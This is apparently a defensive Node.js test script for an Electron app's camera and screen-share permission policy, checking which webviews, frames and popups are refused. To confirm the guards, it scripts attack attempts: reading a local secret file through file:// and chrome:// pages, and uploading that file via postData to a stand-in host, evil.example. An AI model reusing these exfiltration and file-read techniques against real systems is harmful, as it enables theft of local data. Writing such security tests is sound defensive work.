#!/usr/bin/env node
'use strict';

/**
 * Who may turn on a camera in the dashboard partition (capturePolicy.js), asked of the real app: from source, no window on screen, a
 * video FILE as the camera (Chromium's fake device: no check turns a camera on), and every page served by the check itself (the
 * partition's https answered in the app, so nothing is fetched from lbcbot.com or Twitch).
 *
 *   node tools/capture-check.js <camera.y4m>
 *     PLAYWRIGHT_CORE  where playwright-core is (it drives Electron; not a dependency of the app)
 *
 * Each page calls getUserMedia({video}) twice and says what it got. Only the Stream Together call (a <webview> on
 * www.twitch.tv/popout/<login>/guest-star) goes on to ask the person, once, and is granted when they say yes (the check answers through
 * test mode's `__lbcbotTestCallAnswer`: yes for the card's call, no for one a script on the dashboard made). The dashboard, the Twitch
 * window, the presence-only client (also once it drops its marker), another Twitch page in a webview, a frame of another origin inside the
 * call and a webview asking for a partition of its own are refused without asking; a webview starting off Twitch never attaches.
 *
 * Then what a script on the dashboard could try next: the call shares a screen only through the picker, every time (test mode's
 * `__lbcbotTestSharePick`: a fake screen for getDisplayMedia, nothing for the old desktop getUserMedia that skips the screen-share
 * handler; once a pick is made that old API captures the source it names, a known limit this doesn't check); a webview pointed at file://
 * or chrome:// stays where it was, and the partition answers file:// with a refusal; a popup asking for `webviewTag=yes` gets no webviews;
 * any other page with webviews on gets none attached. The host page gets the app's own dashboard wiring (test mode's `__lbcbotDashboardHost`). On code from before a
 * fix, the screen cases that would open the real picker are skipped (and fail).
 */

const fs = require('fs');
const os = require('os');
const path = require('path');

const CAMERA = process.argv[2] && path.resolve(process.argv[2]); // (Chromium reads it from the app's own directory)
const ROOT = path.join(__dirname, '..');
const APP = process.env.CAPTURE_APP || ROOT; // (another checkout of the app, to see the check fail on code before the fix)

const loadPlaywright = () => {
    for (const p of [process.env.PLAYWRIGHT_CORE, 'playwright-core', 'playwright'].filter(Boolean)) { try { return require(p); } catch { /* next */ } }
    throw new Error('playwright-core not found: set PLAYWRIGHT_CORE');
};

let failed = 0;
const check = (name, ok, extra) => {
    if (!ok) failed += 1;
    console.log(`${ok ? 'PASS' : 'FAIL'} ${name}${extra !== undefined ? ` ${JSON.stringify(extra)}` : ''}`);
};

(async () => {
    if (!CAMERA || !fs.existsSync(CAMERA)) { check('a camera FILE is given', false, { CAMERA }); process.exit(1); }
    const { _electron } = loadPlaywright();
    const userData = fs.mkdtempSync(path.join(os.tmpdir(), 'capture-check-data-'));
    const env = { ...process.env };
    delete env.ELECTRON_RUN_AS_NODE;
    Object.assign(env, { LBCBOT_DEV_APP_NAME: 'LBCBot capture check', LBCBOT_DEV_USER_DATA: userData, LBCBOT_TEST_CAMERA: CAMERA, LBCBOT_TEST_HIDDEN: '1' });
    const app = await _electron.launch({ executablePath: require(path.join(ROOT, 'node_modules/electron')), args: [APP], env, cwd: ROOT, timeout: 30000 });
    try {
        await app.firstWindow({ timeout: 20000 });
        const secret = path.join(userData, 'capture-check-secret.txt');
        fs.writeFileSync(secret, 'capture-check-secret-31337');
        const got = await app.evaluate(async ({ app: electronApp, BrowserWindow, session, webContents }, secretFile) => {
            const s = session.fromPartition('persist:lbcbot-dashboard');
            const wired = typeof global.__lbcbotDashboardHost === 'function';
            const asks = [];
            const picks = [];
            global.__lbcbotTestCallAnswer = (url) => { asks.push(new URL(url).pathname); return /^\/popout\/real\//.test(new URL(url).pathname); };
            // (The first pick is a fake screen, Chromium's test source -3: no real screen is read. Every later one is nothing.)
            global.__lbcbotTestSharePick = (url) => { picks.push(new URL(url).pathname); return picks.length === 1 ? { id: 'screen:-3:0', name: 'Fake screen' } : null; };
            // (Every attach anywhere, and whether the app's guard stopped it: registered after the app's own listener on each WebContents.)
            const attaches = [];
            electronApp.on('web-contents-created', (_e, wc) => wc.on('will-attach-webview', (ev, _prefs, params) => {
                setImmediate(() => attaches.push({ host: wc.id, src: params.src, prevented: ev.defaultPrevented }));
            }));
            // (Every page asks for the camera twice once loaded and keeps the answer in its title, after the tag in its address's hash. A
            // presence-marked call drops its marker first, as a page can.)
            const ask = `<script>(async () => {
                const tag = location.hash.slice(1) || location.host;
                if (/lbcbot=presence/.test(location.search) && /guest-star/.test(location.pathname)) history.replaceState(null, '', location.pathname + location.hash);
                const got = (p) => p.then((m) => { m.getTracks().forEach((t) => t.stop()); return 'granted'; }, (e) => 'refused:' + e.name);
                const once = () => got(navigator.mediaDevices.getUserMedia({ video: true }));
                const a = await once();
                const b = await once();
                document.title = tag + '|' + (a === b ? a : a + '/' + b);
            })();</script>`;
            // (The card's call then shares a screen both ways, as a press would: getDisplayMedia needs the page to have been used. Before the
            // fix the first would open the real picker, so it's skipped there.)
            const sharing = `(async () => {
                const got = (p) => p.then((m) => { m.getTracks().forEach((t) => t.stop()); return 'granted'; }, (e) => 'refused:' + e.name);
                const share = ${wired ? "await got(navigator.mediaDevices.getDisplayMedia({ video: true }))" : "'skipped'"};
                const legacy = await got(navigator.mediaDevices.getUserMedia({ audio: false,
                    video: { mandatory: { chromeMediaSource: 'desktop', chromeMediaSourceId: 'screen:-3:0' } } }));
                return ';share=' + share + ';legacy=' + legacy;
            })()`;
            const view = (src, partition = 'persist:lbcbot-dashboard') => `<webview src="${src}" partition="${partition}"></webview>`;
            const page = (url) => {
                const u = new URL(url);
                if (u.host === 'lbcbot.com' && u.pathname === '/other') return `<title>-</title>${view('https://www.twitch.tv/popout/other/guest-star#elsewhere')}`;
                if (u.host === 'lbcbot.com') {
                    return `<title>-</title>${ask}${[
                        view('https://www.twitch.tv/popout/real/guest-star#call'),
                        view('https://www.twitch.tv/settings/notifications?lbcbot=presence#presence'),
                        view('https://www.twitch.tv/popout/real/guest-star?lbcbot=presence#replaced'),
                        view('https://www.twitch.tv/popout/xss/guest-star#xss'),
                        view('https://www.twitch.tv/somebody#twitchPage'),
                        view('https://www.twitch.tv/elsewhere#otherPartition', 'persist:capture-check-other'),
                        view('https://evil.example/page#offsite'),
                    ].join('')}`;
                }
                const frame = u.host === 'www.twitch.tv' && u.pathname === '/popout/real/guest-star' && !u.search
                    ? '<iframe allow="camera" src="https://evil.example/frame#frameInCall"></iframe>' : '';
                return `<title>-</title>${ask}${frame}`;
            };
            const posted = [];
            for (const p of [s, session.fromPartition('persist:capture-check-other')]) {
                p.protocol.handle('https', async (req) => {
                    if (req.method !== 'GET') posted.push(`${req.method}:${(await req.text().catch(() => '')).includes('capture-check-secret') ? 'the file' : 'other'}`);
                    return new Response(page(req.url), { headers: { 'content-type': 'text/html' } });
                });
            }
            const answered = (t) => /\|(granted|refused)/.test(t);
            const titleOf = (wc) => new Promise((resolve) => {
                const end = Date.now() + 15000;
                const look = () => {
                    const t = wc.isDestroyed() ? 'gone' : wc.getTitle();
                    if (answered(t) || Date.now() > end) resolve(t); else setTimeout(look, 50);
                };
                look();
            });
            const until = async (ok, ms = 10000) => {
                const end = Date.now() + ms;
                while (!ok() && Date.now() < end) await new Promise((r) => setTimeout(r, 25));
                return ok();
            };
            const host = new BrowserWindow({ show: false, webPreferences: { partition: 'persist:lbcbot-dashboard', webviewTag: true } });
            if (wired) global.__lbcbotDashboardHost(host.webContents);
            else if (typeof global.__lbcbotGuardWebviews === 'function') global.__lbcbotGuardWebviews(host.webContents);
            const guests = [];
            host.webContents.on('did-attach-webview', (_e, g) => guests.push(g));
            await host.loadURL('https://lbcbot.com/dashboards/1#dashboard');
            const twitchWindow = new BrowserWindow({ show: false, webPreferences: { partition: 'persist:lbcbot-dashboard' } });
            await twitchWindow.loadURL('https://www.twitch.tv/somebody#twitchWindow');
            const out = { dashboard: await titleOf(host.webContents), twitchWindow: await titleOf(twitchWindow.webContents), sessions: {} };
            const atHost = () => attaches.filter((a) => a.host === host.webContents.id);
            await until(() => atHost().length >= 7 && guests.length >= atHost().filter((a) => !a.prevented).length);
            out.attached = guests.length;
            for (const g of guests) {
                const t = await titleOf(g);
                const tag = t.split('|')[0];
                out[tag] = t;
                out.sessions[tag] = g.session === s ? 'dashboard' : 'other';
                if (tag === 'call') {
                    // (The frame of another origin inside the call: its answer is in its own document.)
                    let frame = '';
                    const end2 = Date.now() + 10000;
                    while (!answered(frame) && Date.now() < end2) {
                        const f = g.mainFrame.frames.find((x) => x.url.startsWith('https://evil.example'));
                        frame = f ? await f.executeJavaScript('document.title').catch(() => '') : '';
                        if (!answered(frame)) await new Promise((r) => setTimeout(r, 50));
                    }
                    out.frameInCall = frame || 'none';
                    out.call += await g.executeJavaScript(sharing, true).catch((e) => `;share=error:${e.message}`);
                }
            }
            out.asks = asks.sort();
            out.picks = picks;

            // A script on the dashboard points a webview at this computer's files and reads the page back.
            out.fileRead = await host.webContents.executeJavaScript(`(async () => {
                const w = [...document.querySelectorAll('webview')].find((x) => /somebody/.test(x.getURL()));
                if (!w) return 'no webview';
                try { await w.loadURL(${JSON.stringify(`file://${secretFile}`)}); } catch (e) { /* a refused load still leaves a page to read */ }
                return w.executeJavaScript('document.body ? document.body.innerText : ""').catch((e) => 'error:' + e.message);
            })()`).catch((e) => `error:${e.message}`);

            // ... or at Chromium's own pages, which a host can read back too (devices, frame addresses, the profile's path).
            out.chromeRead = await host.webContents.executeJavaScript(`(async () => {
                const w = [...document.querySelectorAll('webview')].find((x) => x.getURL().includes('/popout/xss/'));
                if (!w) return 'no webview';
                try {
                    const loaded = await w.loadURL('chrome://media-internals').then(() => 'loaded', () => 'refused');
                    w.src = 'chrome://indexeddb-internals';
                    return loaded;
                } catch (e) { return 'threw:' + e.message; }
            })()`).catch((e) => `error:${e.message}`);
            const xss = guests.find((g) => /popout\/xss\//.test(g.getURL()));
            await until(() => !xss || /^chrome:/.test(xss.getURL()), 1500);
            out.chromeAt = xss ? xss.getURL() : 'no webview';
            // ... or sends one somewhere with this computer's file as its body (loadURL's postData: the network service reads the file itself).
            out.postRead = await host.webContents.executeJavaScript(`(async () => {
                const w = [...document.querySelectorAll('webview')].find((x) => x.getURL().includes('/popout/xss/'));
                if (!w) return 'no webview';
                return w.loadURL('https://evil.example/upload', { postData: [{ type: 'file', filePath: ${JSON.stringify(secretFile)} }] })
                    .then(() => 'loaded', () => 'refused');
            })()`).catch((e) => `error:${e.message}`);
            out.posted = posted.slice();
            // The partition's own answer for file://, under whatever a page might find past the webview's rule.
            out.partitionFile = await s.fetch(`file://${secretFile}`).then(async (r) => `${r.status}:${await r.text()}`, (e) => `error:${e.message}`);

            // A script on the dashboard opens a hidden popup asking for webviews, and puts one in it.
            const popupMade = new Promise((resolve) => host.webContents.once('did-create-window', (w) => resolve(w)));
            out.popupOpened = await host.webContents.executeJavaScript(`(() => {
                const w = window.open('', '', 'show=no,webviewTag=yes');
                if (!w) return false;
                w.document.write('<webview src="https://www.twitch.tv/popout/popup/guest-star#popupView" partition="persist:capture-check-other"></webview>');
                return true;
            })()`).catch((e) => `error:${e.message}`);
            const popup = out.popupOpened === true ? await Promise.race([popupMade, new Promise((r) => setTimeout(() => r(null), 5000))]) : null;
            out.popupWebviewTag = popup ? popup.webContents.getLastWebPreferences().webviewTag : 'no popup';

            // Any other page with webviews on (here, one the check makes) gets none attached.
            const other = new BrowserWindow({ show: false, webPreferences: { partition: 'persist:lbcbot-dashboard', webviewTag: true } });
            await other.loadURL('https://lbcbot.com/other');
            await until(() => attaches.some((a) => a.host === other.webContents.id));
            out.otherPage = attaches.filter((a) => a.host === other.webContents.id).map((a) => (a.prevented ? 'blocked' : 'attached')).join(',') || 'no attempt';
            out.liveWebviews = webContents.getAllWebContents().filter((w) => w.getType() === 'webview' && /popout\/(popup|other)\//.test(w.getURL())).length;
            for (const w of [popup, other, host, twitchWindow]) if (w && !w.isDestroyed()) w.destroy();
            return out;
        }, secret);
        const refused = (k) => /\|refused/.test(String(got[k] || ''));
        const part = (k, name) => ((String(got[k] || '').match(new RegExp(`;${name}=([^;]*)`)) || [])[1] || 'none');
        console.log(JSON.stringify(got));
        check('the dashboard page (lbcbot.com) is refused the camera', refused('dashboard'), got.dashboard);
        check('the Twitch window is refused the camera', refused('twitchWindow'), got.twitchWindow);
        check('the presence-only call client is refused the camera', refused('presence'), got.presence);
        check('a presence call that drops its marker is still refused', refused('replaced'), got.replaced);
        check('a frame of another origin inside the call is refused', refused('frameInCall'), got.frameInCall);
        check('another Twitch page in a webview is refused', refused('twitchPage'), got.twitchPage);
        check('a webview asking for a partition of its own is put in the dashboard\'s and refused',
            refused('otherPartition') && got.sessions.otherPartition === 'dashboard', [got.otherPartition, got.sessions.otherPartition]);
        check('a webview starting off Twitch never attaches', got.offsite === undefined && got.attached === 6, [got.offsite, got.attached]);
        check('a call a script made is asked about, and refused when the person says no', refused('xss'), got.xss);
        check('the Stream Together call is asked about and gets the camera when the person says yes', /^call\|granted(;|$)/.test(got.call || ''), got.call);
        check('the person is asked once per call, and about nothing else', JSON.stringify(got.asks) === JSON.stringify(['/popout/real/guest-star', '/popout/xss/guest-star']), got.asks);
        check('the call shares the screen the person picks', part('call', 'share') === 'granted', part('call', 'share'));
        check('the old desktop getUserMedia shares nothing without a pick, even after the camera yes', /^refused/.test(part('call', 'legacy')), part('call', 'legacy'));
        check('the picker is asked once per share, only for the call', JSON.stringify(got.picks) === JSON.stringify(['/popout/real/guest-star', '/popout/real/guest-star']), got.picks);
        check('a webview pointed at file:// reads nothing', typeof got.fileRead === 'string' && got.fileRead !== 'no webview'
            && !got.fileRead.startsWith('error:') && !got.fileRead.includes('capture-check-secret'), String(got.fileRead).slice(0, 80));
        check('a webview pointed at chrome:// stays on its page', got.chromeRead === 'refused' && /^https:\/\/www\.twitch\.tv\/popout\/xss\//.test(got.chromeAt || ''),
            [got.chromeRead, got.chromeAt]);
        check('a webview can\'t send this computer\'s file anywhere', got.postRead === 'refused' && got.posted.length === 0, [got.postRead, got.posted]);
        check('the partition answers file:// with a refusal', got.partitionFile === '403:Not available here', String(got.partitionFile).slice(0, 80));
        check('a popup asking for webviews gets none', got.popupWebviewTag === false && got.liveWebviews === 0, [got.popupWebviewTag, got.liveWebviews]);
        check('a page outside a dashboard gets no webview attached', got.otherPage === 'blocked', got.otherPage);
    } finally {
        await app.close().catch(() => {});
        fs.rmSync(userData, { recursive: true, force: true });
    }
    console.log(failed ? `${failed} FAILED` : 'all passed');
    process.exit(failed ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
